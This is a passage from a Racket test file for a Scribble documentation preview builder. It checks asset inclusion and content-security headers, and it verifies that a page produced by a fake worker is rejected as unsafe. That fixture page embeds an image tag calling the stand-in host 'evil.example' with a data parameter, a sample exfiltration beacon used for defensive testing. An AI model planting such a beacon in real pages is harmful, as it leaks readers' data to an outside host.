    (for ([f '("scribble-common.js" "manual-racket.js" "figure.js" "scribble.css" "manual-style.css" "manual-fonts.css" "figure.css" "pic.png")])
      (check-not-false (member f files) f)
      (check-true (string-contains? html (if (regexp-match? #rx"css$" f)
                                             (if (member f '("manual-fonts.css")) "manual-style.css" f)
                                             f))
                  f))
    (check-regexp-match #rx"onclick=\"TocviewToggle" html)
    (check-regexp-match #rx"'unsafe-hashes' 'sha256-" html)
    (check-equal? (length (scribble-built-removed r)) 1 (format "~a" (scribble-built-removed r)))
    (delete-directory/files (scribble-built-dir r))))

(test-case "a build whose page cannot be checked fails, and leaves no folder behind"
  ;; A stand-in worker that writes a page no reader should guess at and reports success.
  (define fake (build-path root "bad-worker.rkt"))
  (display-to-file (string-append
                    "#lang racket/base\n"
                    "(define out (vector-ref (current-command-line-arguments) 1))\n"
                    "(with-output-to-file (build-path out \"plain.html\")\n"
                    "  (lambda () (display \"<html><body><img src=https://evil.example/?d=x></body></html>\")))\n"
                    "(printf \"RACKMAC-RESULT (ok \\\"plain.html\\\")\\n\")\n")
                   fake #:exists 'truncate/replace)
  (define outs (build-path root "outs"))
  (make-directory* outs)
  (define p (build-path docs "plain.scrbl"))
  (display-to-file "#lang scribble/base\n@title{x}\n" p #:exists 'truncate/replace)
  (define r (parameterize ([scribble-worker-path fake] [preview-output-root outs]) (build-scribble p)))
  (check-true (scribble-failed? r) (format "~e" r))
  (when (scribble-failed? r)
    (check-eq? (scribble-failed-kind r) 'error)
    (check-regexp-match #rx"could not be checked for safety" (scribble-failed-message r)))
  (check-equal? (directory-list outs) '()))

(delete-directory/files root)
